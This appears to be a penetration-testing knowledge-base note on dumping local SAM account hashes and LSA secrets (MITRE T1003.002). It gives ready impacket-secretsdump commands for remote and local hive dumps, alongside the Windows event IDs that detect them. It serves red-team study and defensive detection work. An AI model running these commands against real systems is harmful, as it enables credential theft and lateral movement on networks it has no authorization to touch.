---
note_id: AD-3-06
title: "SAM / LSA secrets dump"
type: technique
phase: cred
mitre: [T1003.002]
impact_tier: standard
state_modifying: false
tools: [impacket]
canvas_node_id: b9b81a9861c4
tags: [active-directory, technique, phase/cred, mitre/T1003.002]
aliases: ["SAM / LSA secrets dump"]
---

# SAM / LSA secrets dump

**MITRE:** `T1003.002`  |  **Phase:** `cred`  |  **Tools:** `impacket`
> **Detection:** Registry hive save/read events; VSS shadow-copy creation.

---

### Affected object / attribute
**Local SAM** and **LSA secrets** on a host.

### Concept (deep)
SAM = local account hashes; LSA secrets = service-account passwords, DPAPI machine keys, cached domain creds. Dump locally (admin) or remotely with `secretsdump`.

### Commands
```bash
# ── Remote secretsdump ───────────────────────────────────────────────
impacket-secretsdump corp.local/administrator:'Password123!'@10.10.10.5

# ── Local hive dump ─────────────────────────────────────────────────
impacket-secretsdump -sam SAM -system SYSTEM -security SECURITY LOCAL
```

### Detection
**4656/4663** on registry hives `SAM`/`SECURITY`; `reg save` (**4688**); LSA secret access.

---

## Connections
- **Parent MOC:** [[03 - Credential Access]]
- **Upstream / Prerequisites:** [[M2 - Domain Foothold]] *(SYSTEM)*
- **Downstream / Next Steps:** [[NTDS.dit extraction]] *(DC secrets)*
- **Tools Used:** [[impacket]]
- **Visual Map:** [[AD.canvas]]
